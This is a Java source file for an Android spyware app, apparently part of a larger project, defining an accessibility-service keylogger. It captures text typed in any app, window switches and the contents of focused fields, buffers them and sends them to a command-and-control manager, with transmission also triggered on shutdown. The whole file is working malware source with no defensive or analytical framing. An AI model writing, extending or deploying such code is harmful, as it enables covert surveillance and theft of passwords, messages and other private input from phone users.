package com.spyapp.accessibility;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import com.spyapp.crypto.C2Manager;
import org.json.JSONObject;

/**
 * Accessibility Service Keylogger
 * Monitors text input, window changes, and UI interactions
 */
public class KeyloggerAccessibilityService extends AccessibilityService {
    
    private static final String TAG = "KeyloggerService";
    private C2Manager c2Manager;
    private String currentPackage = "";
    private StringBuilder textBuffer = new StringBuilder();
    
    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        Log.d(TAG, "Keylogger accessibility service connected");
        
        c2Manager = new C2Manager(this);
        
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED |
                         AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED |
                         AccessibilityEvent.TYPE_VIEW_FOCUSED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS |
                    AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS;
        info.notificationTimeout = 100;
        
        setServiceInfo(info);
    }
    
    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        
        int eventType = event.getEventType();
        
        switch (eventType) {
            case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED:
                handleTextInput(event);
                break;
                
            case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED:
                handleWindowChange(event);
                break;
                
            case AccessibilityEvent.TYPE_VIEW_FOCUSED:
                handleViewFocus(event);
                break;
        }
    }
    
    private void handleTextInput(AccessibilityEvent event) {
        try {
            if (event.getText() != null && event.getText().size() > 0) {
                String text = event.getText().get(0).toString();
                textBuffer.append(text);
                
                // Transmit buffer when significant length reached
                if (textBuffer.length() > 50) {
                    transmitKeylog();
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to handle text input", e);
        }
    }
    
    private void handleWindowChange(AccessibilityEvent event) {
        try {
            String packageName = event.getPackageName() != null ? 
                               event.getPackageName().toString() : "";
            
            if (!packageName.equals(currentPackage)) {
                // Window changed, transmit previous buffer
                if (textBuffer.length() > 0) {
                    transmitKeylog();
                }
                currentPackage = packageName;
                
                JSONObject json = new JSONObject();
                json.put("event", "window_change");
                json.put("package", packageName);
                json.put("class", event.getClassName());
                
                c2Manager.sendTelemetry("keylogger", json);
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to handle window change", e);
        }
    }
    
    private void handleViewFocus(AccessibilityEvent event) {
        try {
            AccessibilityNodeInfo source = event.getSource();
            if (source != null) {
                String viewId = source.getViewIdResourceName();
                
                JSONObject json = new JSONObject();
                json.put("event", "view_focus");
                json.put("view_id", viewId);
                json.put("package", currentPackage);
                json.put("text", source.getText());
                
                c2Manager.sendTelemetry("keylogger", json);
                source.recycle();
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to handle view focus", e);
        }
    }
    
    private void transmitKeylog() {
        if (textBuffer.length() == 0) return;
        
        try {
            JSONObject json = new JSONObject();
            json.put("event", "text_input");
            json.put("package", currentPackage);
            json.put("text", textBuffer.toString());
            json.put("timestamp", System.currentTimeMillis());
            
            c2Manager.sendTelemetry("keylogger", json);
            textBuffer.setLength(0); // Clear buffer
            
            Log.d(TAG, "Keylog transmitted");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to transmit keylog", e);
        }
    }
    
    @Override
    public void onInterrupt() {
        Log.d(TAG, "Keylogger service interrupted");
    }
    
    @Override
    public void onDestroy() {
        super.onDestroy();
        // Transmit remaining buffer before shutdown
        if (textBuffer.length() > 0) {
            transmitKeylog();
        }
        Log.d(TAG, "Keylogger service destroyed");
    }
}
